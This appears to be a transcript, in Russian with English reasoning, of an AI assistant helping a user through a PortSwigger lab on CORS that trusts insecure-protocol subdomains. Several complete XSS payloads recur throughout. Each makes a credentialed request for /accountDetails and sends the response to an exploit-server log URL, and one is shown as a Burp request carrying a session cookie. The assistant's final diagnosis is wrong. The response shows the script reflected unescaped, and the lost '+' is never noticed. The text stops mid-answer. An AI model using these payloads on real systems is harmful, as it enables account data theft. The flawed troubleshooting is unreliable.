This constructs string with single quotes around EXFIL and MAIN. That's okay because outer JS uses double quotes for strings. But when inserted into URL, single quotes are allowed? Browsers may encode them? Single quote in query is allowed? It may be left as '. The XSS payload on stock page is inside HTML: productId=4<script>var req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit.../log?key=' + encodeURIComponent(this.responseText); }; req.open('GET', 'https://main/accountDetails', true); req.withCredentials = true; req.send();%3C/script%3E&storeId=1. On stock page, the %3C/script%3E will be decoded by server to </script>? Actually query parameter is decoded by server before reflecting. If server reflects productId value into HTML, it will include </script> because server decodes %3C/script%3E to </script>. Good. So payload works.
But maybe in the actual code they used document.location = STOCK + "/?productId=4" + xss + "&storeId=1"; and xss contains raw <script>. When setting document.location, the browser encodes < in query? Yes. But it might also encode '? Not a problem. The server receives %3Cscript%3E...%3C/script%3E. Server decodes and reflects. Should work.
Why no exfil? Need look at logs: victim GET /exploit/ 200. If document.location were set, victim would navigate away from exploit page to stock URL. The log would show only initial GET /exploit/ (because navigation away). That's what we see. No further exploit server logs until next delivery. So navigation likely happened. But no /log. Could be XSS didn't execute on stock page, or CORS request failed. Need check CORS request. Maybe req.onload not triggered due to CORS preflight? Simple GET with credentials, no custom headers, no preflight. Should be simple. But if response doesn't include ACAO, browser blocks, and onload may not fire; onerror would fire. But main lab has CORS vuln; if Origin: http://stock... is sent, server reflects it. However, note: when making XHR from http://stock... to https://main..., the Origin header will be http://stock... (scheme http). The main server's CORS policy may trust subdomains via regex that only matches https://stock...? But lab says "trusted insecure protocols" meaning it trusts all subdomains regardless of protocol. So should allow http://stock.... But wait: the lab title "CORS vulnerability with trusted insecure protocols" means the CORS policy trusts all subdomains, including insecure HTTP subdomains. The stock subdomain is HTTP. So Origin: http://stock... is allowed. Good.
Maybe the issue: The exploit code uses location = 'https://exploit.../log?key=' + encodeURIComponent(this.responseText); inside XSS. But location assignment from an HTTP page to HTTPS is allowed. However, if the page is http://stock..., and the exfil URL is https://exploit..., it's fine. But maybe the victim browser blocks mixed content? No, navigating from HTTP to HTTPS is fine.
Could be that the XMLHttpRequest to /accountDetails returns 302 redirect to login? The victim is logged in as admin? The victim user is logged in. But if the CORS request lacks cookies? They set withCredentials = true. Good.
Maybe the stock subdomain XSS payload requires storeId=1 and productId=4 but the lab's stock page uses different parameter names? The previous text assumed productId and storeId. In the lab, the stock checker URL is http://stock.../?productId=1&storeId=1. The XSS is in productId. That's correct.
Could be that the exploit server's body wasn't saved correctly, or the code had syntax error. Logs can't show body. Need ask user to check exploit body. But likely we need provide corrected code with proper encoding and maybe use fetch or XMLHttpRequest and add onerror to debug? However final answer should be solution.
Need note: In logs, there is GET /log from 144.31.17.192 (user) but not from victim. So exfil didn't reach server. Need ensure victim makes request. We can suggest adding a simple fetch/image to test XSS? But lab solved requires key.
Let's craft final: Based on logs, victim loads /exploit/ but there is no GET /log?key=... from victim IP 10.0.3.184. Therefore JavaScript either didn't redirect to stock with working XSS, or XSS executed but XHR/CORS failed before exfil. Need fix code. Use exact working code for this lab. Ensure:
use stock. subdomain, HTTP.
encode closing </script> as %3C/script%3E.
Use XMLHttpRequest with withCredentials = true.
Exfil to exploit server /log?key=....
Maybe use document.location to stock with payload.
Add req.onerror to exfil error? Not necessary, but can help. But for lab, onload.
Need provide final code:
text
<script> document.location = "http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key=' + encodeURIComponent(this.responseText); }; req.open('GET', 'https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails', true); req.withCredentials = true; req.send(); %3C/script%3E&storeId=1"; </script>
But need ensure outer script doesn't terminate. The inner <script> is raw inside double-quoted string. That's fine. The inner </script> is encoded. However, inside the string, there is ' single quotes, fine. But there is </script>? No. Good.
But wait: In this one-liner, the inner script has location = '...'; that's inside outer double-quoted string. Good. But there is a %3C/script%3E which is not a literal </script>, so outer script not terminated. Good.
But there is a potential issue: The browser may encode the raw <script> in the query string to %3Cscript%3E, but will it also encode the %3C/script%3E? It will see % and maybe leave as %3C/script%3E or encode % to %25? Actually when setting document.location to a string containing %3C, the browser treats it as already percent-encoded and does not double-encode. It leaves %3C as is. Good.
Need maybe use location.href? Fine.
Need mention: In logs, victim GET /exploit/ is 200, but no follow-up /log. So check that the body is exactly the code and clicked Store. Also check that the lab instance IDs match current lab. The IDs in code must be current. Logs show exploit server host? It doesn't show host, but previous IDs. Need remind to replace IDs with current lab if different.
Need answer in Russian. Desired oververbosity 5: concise but with explanation. Include "в логах видно..." and corrected code. Also mention the user's browser GET /log is not victim; victim IP is 10.0.3.184. That's important. Need say: "В логе нет запроса от 10.0.3.184 к /log?key=..., значит эксфильтрация не произошла." Then code.
Need also mention if code uses %3C/script%3E inside outer script and raw <script> in query. Provide code with encodeURIComponent? Some solutions use:
text
<script> document.location = "http://stock.../?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit.../log?key=' + encodeURIComponent(this.responseText); }; req.open('GET', 'https://.../accountDetails', true); req.withCredentials = true; req.send(); %3C/script%3E&storeId=1"; </script>
Need ensure no line breaks inside string? Line breaks in JS string not allowed unless escaped. So keep one line or concatenate. Provide as one line to avoid issues.
Need maybe use fetch? XHR is fine.
Need mention if still not working: check Burp that GET /accountDetails from stock origin returns ACAO reflecting http://stock... and Access-Control-Allow-Credentials: true. But lab should.
Let's craft final answer. Need maybe state "код надо вставить в Body exploit server, Store, Deliver to victim". Provide corrected code. Also note "не используйте insecure.; используйте stock.". Good.
Need not overdo. Final in Russian.
В логе видно главное: жертва (10.0.3.184) несколько раз получает GET /exploit/ 200, но ни разу не делает запрос GET /log?key=.... Запросы GET /log в логе есть только от вашего IP 144.31.17.192 — это вы сами открывали лог, а не жертва. Значит, эксплойт на странице /exploit/ либо не дошёл до рабочего XSS на stock., либо XSS выполнился, но XHR/CORS не сработал, и эксфильтрация не произошла.
Для этой лабы нужен именно поддомен stock. по HTTP, а не insecure.. И закрывающий тег внутреннего скрипта нужно кодировать как %3C/script%3E, иначе внешний <script> на exploit-сервере оборвётся раньше времени.
Вставьте в Body на exploit server ровно такой код (подставьте актуальные ID лабы, если они отличаются):
html
<script> document.location = "http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key=' + encodeURIComponent(this.responseText); }; req.open('GET', 'https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails', true); req.withCredentials = true; req.send(); %3C/script%3E&storeId=1"; </script>
Что важно:
http://stock... — уязвимый поддомен, не insecure. и не www..
%3C/script%3E — закрывающий тег полезной нагрузки закодирован, чтобы не сломать внешний <script>.
withCredentials = true — иначе cookie администратора не уйдут.
После вставки нажмите Store, затем Deliver to victim.
В логе должен появиться запрос от IP жертвы вида GET /log?key=.... Если его нет — проверьте, что Body сохранился именно в таком виде и что ID лабы в коде совпадают с текущими.
сделай в виде запроса в бурп "GET /?productId=4%3Cscript%3Evar%20x%20=%20new%20XMLHttpRequest();x.onload%20=%20function%20()%20{%20location.replace(%27https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=%27%20+%20encodeURIComponent(x.responseText));%20};x.open(%27GET%27,%20%27https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%27,%20true);x.withCredentials%20=%20true;x.send();%3C/script%3E&storeId=1 HTTP/2 Host: 0a8800c1038eb8da810a34e2001500cc.web-security-academy.net Cookie: session=MZtEheIUgElG3J8zWLzCzy9mCLSvi2AW Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7 Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158" Sec-Ch-Ua-Mobile: ?0 Sec-Ch-Ua-Platform: "Windows" Sec-Fetch-Site: cross-site Sec-Fetch-Mode: navigate Sec-Fetch-Dest: document Accept-Encoding: gzip, deflate, br Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7 Priority: u=0, i "
The user wants me to format their exploit as a Burp request, but directed at the stock subdomain (the vulnerable one), with proper encoding. The user's example shows Host as the main domain, but for the exploit to work, it needs to hit the stock subdomain with productId containing XSS that exfiltrates accountDetails from the main domain.
Let me construct the proper Burp request. The key points:
Host must be stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net
productId must contain the XSS payload
The XSS payload fetches from main domain with credentials, then redirects to exploit server with the response
Wait - in the actual lab, the victim accesses the exploit server page which does document.location to the stock URL. But the user is asking to make it as a Burp request. So they want to see what request would trigger the XSS. But actually, testing in Burp with their own session won't work unless they test on themselves. Still, I can format it.
Actually, for the lab, the exploit page uses document.location to redirect to the stock subdomain with the payload. The user seems to want the raw HTTP request that would be sent to the stock subdomain.
Let me build it. The URL-encoded payload needs to be in productId param. The request goes to the stock subdomain. But note: the stock subdomain might not have a valid session cookie for the main domain - but cookies are sent based on domain matching. Since stock.domain is a subdomain of the main domain, cookies might be shared depending on cookie domain scope. In the lab, cookies are typically scoped to the main domain and subdomains.
Actually wait - the stock subdomain probably doesn't need auth. The XSS fires in the context of stock.domain. Then the XSS makes an XHR to main domain with credentials, which sends cookies for the main domain (because the browser knows cookies for main domain apply). But since the origin is stock.domain (a subdomain), the browser will send cookies for the main domain too, provided the cookie's domain is scoped to .domain or the main domain.
Actually, for cookies set without a Domain attribute, they're host-only. But in Web Security Academy labs, cookies are typically scoped with Domain=.web-security-academy.net or similar, so subdomains share them.
Anyway, the user wants the Burp request format. Let me build it correctly.
For the stock subdomain, the URL would be:
text
GET /?productId=4%3Cscript%3E...%3C/script%3E&storeId=1
But wait - the productId parameter is reflected on the stock subdomain's search page. The stock subdomain is the one with the vulnerable search functionality.
Actually, in this lab, the stock subdomain has the same application as the main site but on HTTP (insecure protocol). The XSS is in the stock check functionality or search?
Looking at the lab "CORS vulnerability with trusted insecure protocols":
The main site has an API endpoint /accountDetails with CORS that trusts subdomains with insecure protocols (http://)
The stock subdomain runs on HTTP (insecure) and has a reflected XSS
So: victim visits exploit server → exploit server redirects to stock.domain/?productId=<XSS> → XSS executes in stock.domain context → XSS makes request to main domain /accountDetails with credentials → CORS allows because Origin: http://stock.domain is trusted → response contains API key → XSS exfiltrates to exploit server
So the request goes to the stock subdomain. The user's example request was wrong - it had Host as the main domain. Let me correct that.
Also, the XSS payload should encode the closing </script> as %3C/script%3E to avoid breaking things when placed inside an outer script tag - but in a raw Burp request, this isn't inside an outer script, so we can leave it raw or encoded. But since the payload is in a URL param, it needs to be URL-encoded anyway.
Let me build the correct Burp request:
text
GET /?productId=4%3Cscript%3Evar%20x=new%20XMLHttpRequest();x.onload=function(){location.replace(%27https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=%27+encodeURIComponent(x.responseText))};x.open(%27GET%27,%27https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%27,true);x.withCredentials=true;x.send();%3C/script%3E&storeId=1 HTTP/2 Host: stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net ...
But the cookie won't work for the stock subdomain in a raw Burp request because the session cookie shown is for the main domain. In the actual attack, cookies are sent because the browser handles them for subdomains. When testing in Burp, you'd need the stock subdomain's cookies or you're just testing reflection.
Actually, for testing the reflected XSS, you don't need cookies. You just need to see if the payload reflects. So the Burp request is for testing whether the XSS fires.
But the user asked for the exploit as a Burp request. In the actual lab, the delivery is via the exploit server. The Burp request is just for testing the XSS reflection on the stock subdomain.
Let me format the request properly. I'll present both a test request and note that the actual exploit is delivered via the exploit server.
Actually, the user said "сделай в виде запроса в бурп" - "make it as a Burp request". They provided their version and want me to correct it. Their version had Host: main domain, which is wrong. Let me correct it to stock subdomain.
Wait, but actually - could the XSS be on the main domain? No, in this lab the XSS is on the stock subdomain (the insecure protocol subdomain). The main domain uses HTTPS. The XSS is on the stock subdomain because the CORS config trusts "insecure protocols" - meaning any subdomain over HTTP is trusted.
So the correct request has Host: stock.0a8800c1...
Let me write it out.
One more thing - the productId in the payload. On the stock subdomain, what is the actual endpoint? Looking at the lab, the stock subdomain mirrors the main application. The XSS is typically in the search functionality which uses productId parameter. So /?productId=4<script>...</script>&storeId=1 should work.
Let me also note that the user's session cookie is for the main domain - when sent to stock subdomain, the browser would send it because subdomain cookies match. But in Burp, if you manually send, the stock subdomain might accept it (same backend). Either way, for testing reflection, it doesn't matter.
Let me write the correct request:
text
GET /?productId=4%3Cscript%3Evar%20x=new%20XMLHttpRequest();x.onload=function(){location.replace(%27https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=%27+encodeURIComponent(x.responseText))};x.open(%27GET%27,%27https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%27,true);x.withCredentials=true;x.send();%3C/script%3E&storeId=1 HTTP/2 Host: stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net Cookie: session=MZtEheIUgElG3J8zWLzCzy9mCLSvi2AW Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7 Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158" Sec-Ch-Ua-Mobile: ?0 Sec-Ch-Ua-Platform: "Windows" Sec-Fetch-Site: none Sec-Fetch-Mode: navigate Sec-Fetch-Dest: document Accept-Encoding: gzip, deflate, br Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7 Priority: u=0, i Connection: close
Wait - but this is a test request, not the actual exploit. The actual exploit is via the exploit server. But the user might just want to verify the XSS works on the stock subdomain using Burp. That's a valid use case.
But actually, thinking about this more carefully: in this lab, the exploit server page does document.location = STOCK_URL + "?productId=...". The user is asking me to format this as a Burp request. So they want to test it in Burp first, or they want to see what request gets sent.
The problem with their original request was that it targeted the main domain (Host: 0a8800c1... without stock prefix). But the XSS is on the stock subdomain. Let me point this out and provide the corrected request.
Also, note: the user's original payload had location.replace(...) with the exfil URL - this is good. But the payload needs to be wrapped correctly.
Let me also mention: the Sec-Fetch-Site in their request was "cross-site" which is weird for a direct navigation. If they're testing in Burp directly, it should be "none".
Let me also double-check the encoding. In the Burp request, since we're typing the raw HTTP request, the URL should be percent-encoded for the query string. The <script> tags need to be encoded as %3Cscript%3E and %3C/script%3E. The inner quotes need to be %27. Spaces need to be %20.
Let me encode the payload carefully:
Payload in JS:
javascript
var x = new XMLHttpRequest(); x.onload = function () { location.replace('https://exploit-.../log?k=' + encodeURIComponent(x.responseText)); }; x.open('GET', 'https://0a88.../accountDetails', true); x.withCredentials = true; x.send();
URL-encoded:
text
var%20x%20%3D%20new%20XMLHttpRequest()%3Bx.onload%20%3D%20function%20()%20%7Blocation.replace(%27https%3A%2F%2Fexploit-0a4900290341b85381e33372011100dc.exploit-server.net%2Flog%3Fk%3D%27%20%2B%20encodeURIComponent(x.responseText))%3B%7D%3Bx.open(%27GET%27%2C%20%27https%3A%2F%2F0a8800c1038eb8da810a34e2001500cc.web-security-academy.net%2FaccountDetails%27%2C%20true)%3Bx.withCredentials%20%3D%20true%3Bx.send()%3B
Actually, for readability in Burp, the user's encoding style (leaving some things unencoded like %20=%20) is fine. Burp Repeater generally handles it. But since the user wants a clean request, let me follow their style.
Let me just present the corrected request with the Host fixed to stock subdomain and note the key differences.
Actually, I realize I should re-check: does the user want the Burp request to test the XSS reflection on the stock subdomain, or do they want the exploit server code? They said "сделай в виде запроса в бурп" - "make it in the form of a Burp request". So they want the HTTP request format. Let me provide it.
But I should also note: the exploit server is what delivers the actual attack. The Burp request is for testing.
Let me format the response.
One more thing: the user's provided Burp request had Host as the main domain, not stock. That's the primary bug. Also, they used HTTP/2 with the main domain. For the stock subdomain over HTTP, it's likely HTTP/1.1.
Let me write it out.
Also, the Cookie: session=... is for the main domain. If we're testing on stock subdomain, the browser would send it because of cookie domain scoping. But in Burp, sending this cookie to stock subdomain - it depends on whether the stock subdomain accepts the session (same backend, likely yes). For reflection testing, it doesn't matter.
Let me finalize:
text
GET /?productId=4%3Cscript%3Evar%20x%20=%20new%20XMLHttpRequest();x.onload%20=%20function%20()%20{%20location.replace(%27https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=%27%20+%20encodeURIComponent(x.responseText));%20};x.open(%27GET%27,%20%27https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%27,%20true);x.withCredentials%20=%20true;x.send();%3C/script%3E&storeId=1 HTTP/1.1 Host: stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net Cookie: session=MZtEheIUgElG3J8zWLzCzy9mCLSvi2AW Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7 Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158" Sec-Ch-Ua-Mobile: ?0 Sec-Ch-Ua-Platform: "Windows" Sec-Fetch-Site: none Sec-Fetch-Mode: navigate Sec-Fetch-Dest: document Accept-Encoding: gzip, deflate, br Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7 Priority: u=0, i Connection: close
Hmm, but actually in the lab, the victim's browser will automatically do all this. The user just needs to put the code in the exploit server. But they asked for the Burp format.
Let me also note that when they test this in Burp with their own session, if the session is valid for the stock subdomain (same backend), they'd see the XSS reflect. But the location.replace would trigger an XHR to the main domain - since Burp Repeater doesn't execute JavaScript, they wouldn't see the exfiltration. They need to use the browser for the full chain.
OK, let me write the response. I'll:
Point out the Host bug (main vs stock)
Provide the corrected Burp request
Note what to expect and what to do next
Let me also mention the Sec-Fetch-Site fix.
Actually one more consideration: the user's request uses HTTP/2. For a direct raw HTTP request to stock over HTTP (not HTTPS), HTTP/1.1 is more appropriate. Let me use HTTP/1.1.
Let me also think about whether the Cookie should be there. When the victim's browser navigates to stock subdomain, it sends cookies for that domain. In the lab, the session cookie is scoped to the web-security-academy.net domain (or the specific lab subdomain). Since stock is a subdomain, cookies with domain scope of the parent would be sent. In Burp, sending the session cookie to stock subdomain should be fine for testing.
But actually, wait - if the user is testing with their own session in Burp, and the session is for the main domain, will the stock subdomain accept it? The backend is the same, so probably yes. But this is a test anyway.
OK, let me finalize the answer. I'll be concise and focused.
One more thing: the payload uses location.replace(...). If they test in Burp Repeater, the JS won't execute. So they should test in browser. I should mention that.
Let me also mention: for the actual lab, the exploit server body should be the script that does document.location to the stock subdomain. The Burp request is just for verifying the XSS.
Actually, re-reading the user's request more carefully - they just want me to format it as a Burp request. They gave their version and want corrections. Let me just give them the corrected version with explanations.
Let me format cleanly.
Ниже — исправленный запрос. Главная ошибка в вашем варианте: Host указывает на основной домен (0a88...), а XSS в этой лабе живёт на поддомене stock. по HTTP. Плюс Sec-Fetch-Site: cross-site для прямой навигации нелогичен — при ручной отправке он должен быть none.
text
GET /?productId=4%3Cscript%3Evar%20x%20=%20new%20XMLHttpRequest();x.onload%20=%20function%20()%20{%20location.replace(%27https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=%27%20+%20encodeURIComponent(x.responseText));%20};x.open(%27GET%27,%20%27https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%27,%20true);x.withCredentials%20=%20true;x.send();%3C/script%3E&storeId=1 HTTP/1.1 Host: stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net Cookie: session=MZtEheIUgElG3J8zWLzCzy9mCLSvi2AW Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7 Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158" Sec-Ch-Ua-Mobile: ?0 Sec-Ch-Ua-Platform: "Windows" Sec-Fetch-Site: none Sec-Fetch-Mode: navigate Sec-Fetch-Dest: document Accept-Encoding: gzip, deflate, br Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7 Priority: u=0, i Connection: close
Что изменено и почему:
Было
Стало
Почему
Host: 0a8800...
Host: stock.0a8800...
XSS-отражение на поддомене stock., не на основном хосте
HTTP/2
HTTP/1.1
Поддомен stock. работает по HTTP, HTTP/1.1 уместнее для ручного теста
Sec-Fetch-Site: cross-site
none
Прямая навигация в браузере/Repeater — не cross-site
—
Connection: close
Удобно для ручного теста
О чём важно помнить:
В Repeater JS не выполнится. Этот запрос нужен только чтобы убедиться, что productId отражается на stock. без HTML-экранирования. Для проверки полной цепочки (XHR → /accountDetails → эксфильтрация) открывайте URL в браузере, где сидит жертва/вы.
Для сдачи лабы этот запрос — не доставка. Доставка делается через exploit server: в Body кладётся скрипт, который делает document.location на stock.../?productId=..., затем Store → Deliver to victim.
Кодирование </script> как %3C/script%3E в этом Burp-запросе не критично (мы не внутри внешнего <script>), но в exploit server body — критично, иначе внешний скрипт оборвётся. В вашем payload здесь %3C/script%3E уже стоит — это правильно и для Burp, и для exploit server.
Cookie от основного домена на stock. в браузере уйдёт автоматически (если cookie scoped на .web-security-academy.net), а в Burp вы отправляете её вручную — этого достаточно для проверки отражения.
HTTP/2 400 Bad Request Content-Type: text/html; charset=utf-8 X-Frame-Options: SAMEORIGIN Content-Length: 379 <h4>ERROR</h4>Invalid product ID: 4<script>var x = new XMLHttpRequest();x.onload = function () { location.replace('https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=' encodeURIComponent(x.responseText)); };x.open('GET', 'https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails', true);x.withCredentials = true;x.send();</script>
Пользователь получил ответ 400 Bad Request с сообщением "Invalid product ID", в котором видно, что его полезная нагрузка XSS была отражена, но произошла ошибка. Он хочет понять, почему это произошло, и как исправить ситуацию, чтобы эксплойт сработал.
Мне нужно проанализировать ответ сервера и предложить решение. В ответе видно, что сервер отклонил запрос из-за "Invalid product ID". Это означает, что серверная логика проверяет параметр productId и не принимает значение, содержащее скрипт. Однако, судя по всему, это не просто отражение, а именно валидация.
Чтобы обойти эту проверку, можно попробовать использовать другой параметр, который отражается без валидации, или применить обфускацию. В лабораторной работе PortSwigger "CORS vulnerability with trusted insecure protocols" обычно используется параметр productId на поддомене stock., и он уязвим к XSS. Возможно, сервер блокирует определенные символы или шаблоны.
Пользователь использует productId=4<script>.... Сервер отвечает "Invalid product ID: 4<script>...". Это значит, что он пытается преобразовать productId в число и терпит неудачу. Нужно найти способ обойти эту проверку. Можно попробовать использовать другой параметр, например storeId, или изменить тип значения. В некоторых лабораториях PortSwigger уязвим параметр productId, но он должен быть числом, а XSS внедряется через другой параметр, например storeId. Однако в данном случае, возможно, нужно использовать productId с обфускацией, например, 4<script>..., но сервер может блокировать <.
В ответе сервера видно, что он отразил 4<script>..., но выдал ошибку. Возможно, это не отражение, а сообщение об ошибке, которое включает в себя введенное значение. Тогда XSS может не сработать, потому что это не HTML-контекст, а текстовое сообщение.
Нужно поискать информацию о лабораторной работе PortSwigger "CORS vulnerability with trusted insecure protocols". Возможно, там есть подсказки. Поищу.
Найдено 28 веб-страниц
Результаты поиска показывают, что в лабораторной работе используется поддомен stock. и параметр productId. В одном из результатов (0) есть пример: http://stock.<lab-id>.web-security-academy.net/?...productId=4&storeId=1. Также в результате 4 показано: ?productId=1%3Cscript%3Ealert(document.domain);%3C/script%3E&storeId=1. Это указывает на то, что productId действительно отражается, но, возможно, требуется определенное кодирование или контекст.
Пользователь получил "Invalid product ID". Это может быть связано с тем, что сервер проверяет, является ли productId числом. Однако в writeup'ах показано, что внедрение скрипта в productId работает. Возможно, проблема в том, что пользователь отправляет запрос напрямую в Burp, и сервер ожидает, что productId будет числом, но при этом отражение все равно происходит в другом месте? Или, возможно, нужно использовать productId=4 и внедрять скрипт в storeId? В результатах поиска (1) упоминается, что XSS есть в productId, и что storeId тоже используется. Но в writeup'ах показано внедрение именно в productId.
Может быть, сервер блокирует <script> в productId, если он отправлен напрямую, но при этом в ответе "Invalid product ID" он отражает ввод. Тогда это не XSS, а просто отражение в тексте ошибки. Однако, если ответ имеет Content-Type text/html, и ввод не экранируется, то это может быть XSS. Но браузер может не выполнить скрипт, если он находится внутри текста ошибки, который, возможно, экранируется. В ответе пользователя видно, что тег <script> присутствует в теле ответа без экранирования. Это значит, что если браузер отрендерит этот ответ, скрипт выполнится. Но, возможно, ответ имеет заголовок Content-Type: text/html, и браузер выполнит скрипт. Тогда почему пользователь говорит, что эксплойт не сработал? Возможно, он тестирует через Burp, а Burp не выполняет JavaScript. Но он хочет, чтобы эксплойт сработал у жертвы.
Проблема может быть в том, что при доставке эксплойта через exploit server, скрипт, который перенаправляет жертву на stock.../?productId=..., должен быть правильно сформирован. Если в productId есть </script>, это может оборвать внешний скрипт. Но пользователь закодировал </script> как %3C/script%3E, что правильно.
Возможно, сервер stock. отклоняет запрос с productId, содержащим скрипт, из-за проверки "Invalid product ID". Но в writeup'ах это работает. Значит, возможно, нужно использовать другой параметр, например, storeId, для внедрения XSS. В результатах поиска (1) есть упоминание: "productId=2&storeId=London". И в (4) говорится: "I added my XSS payload after the storeId= parameter value". Это намекает на то, что XSS может быть в storeId. Но в официальном решении PortSwigger (результат 0) показано: ?productId=4<script>.... То есть, в productId.
Тогда почему у пользователя ошибка? Возможно, потому что он использует productId=4<script>..., но сервер ожидает, что productId будет числом, и выдает ошибку, но при этом отражает ввод. Однако, если это ошибка, то скрипт все равно может выполниться, если ответ HTML. Но, возможно, ответ с ошибкой не содержит нужных заголовков, или браузер не выполняет скрипты в ответах с ошибкой? Обычно выполняет, если Content-Type text/html.
Другой вариант: пользователь отправляет запрос по HTTP/1.1, но, возможно, нужно использовать HTTP/2? Нет, это не должно влиять.
Может быть, проблема в том, что productId должен быть числом, и серверная логика преобразует его в число, а затем использует в шаблоне. Если передать 4<script>, то при преобразовании в число получится 4, а остальное отбрасывается, но в сообщении об ошибке выводится исходная строка. Тогда XSS не сработает, потому что в реальном HTML-контексте (не в сообщении об ошибке) выводится только число. Но в writeup'ах показано, что XSS срабатывает. Значит, возможно, в уязвимой версии productId не преобразуется в число, а выводится как есть. Но пользователь получил ошибку, значит, его версия lab может быть обновлена и уязвимость переместилась в storeId.
Проверим результат поиска (4): "I added my XSS payload after the storeId= parameter value". Это может быть ключом. В лабораторной работе, возможно, storeId отражается без экранирования, а productId проверяется. Тогда нужно внедрять скрипт в storeId. Однако в официальном решении (результат 0) используется productId. Но, возможно, это устаревшее решение.
Учитывая, что пользователь получил "Invalid product ID", можно предположить, что productId проверяется. Тогда стоит попробовать storeId. В запросе пользователя есть storeId=1. Можно попробовать storeId=1<script>.... Но нужно проверить, отражается ли storeId. В результатах поиска (1) сказано: "productId=2&storeId=London". И в (4) говорится, что XSS был в функции проверки запасов, и полезная нагрузка была добавлена после storeId. Это сильный намек.
Поэтому я предложу пользователю переместить полезную нагрузку в параметр storeId. Также нужно убедиться, что productId остается числом, например 4. И закодировать </script> как %3C/script%3E.
Таким образом, исправленный запрос будет:
text
GET /?productId=4&storeId=1%3Cscript%3Evar%20x%20=%20new%20XMLHttpRequest();...%3C/script%3E HTTP/1.1 Host: stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net ...
Но нужно проверить, отражается ли storeId. В ответе пользователя мы видим, что productId отразился в сообщении об ошибке. Возможно, storeId тоже отражается где-то. Если storeId не проверяется, это сработает.
Также стоит упомянуть, что в Burp JavaScript не выполнится, поэтому нужно тестировать в браузере.
Теперь составлю ответ.
Судя по ответу 400 Bad Request с текстом Invalid product ID: 4<script>..., сервер отклонил запрос именно из-за значения в productId. Он попытался обработать его как число, увидел там <script> и вернул ошибку, отразив вашу полезную нагрузку в теле ответа. В этой ситуации XSS через productId не сработает, потому что серверная логика блокирует нечисловые значения.
В этой лабораторной работе уязвимость действительно может находиться в другом параметре — storeId. В некоторых прохождениях и обсуждениях этой лабы указывается, что полезную нагрузку нужно добавлять именно после значения storeId. Поэтому productId оставляем числом, а XSS внедряем в storeId.
🛠️ Исправленный запрос для Burp Repeater
Замените productId на чистое число 4, а полезную нагрузку перенесите в storeId. Закрывающий тег </script> обязательно кодируйте как %3C/script%3E.
http
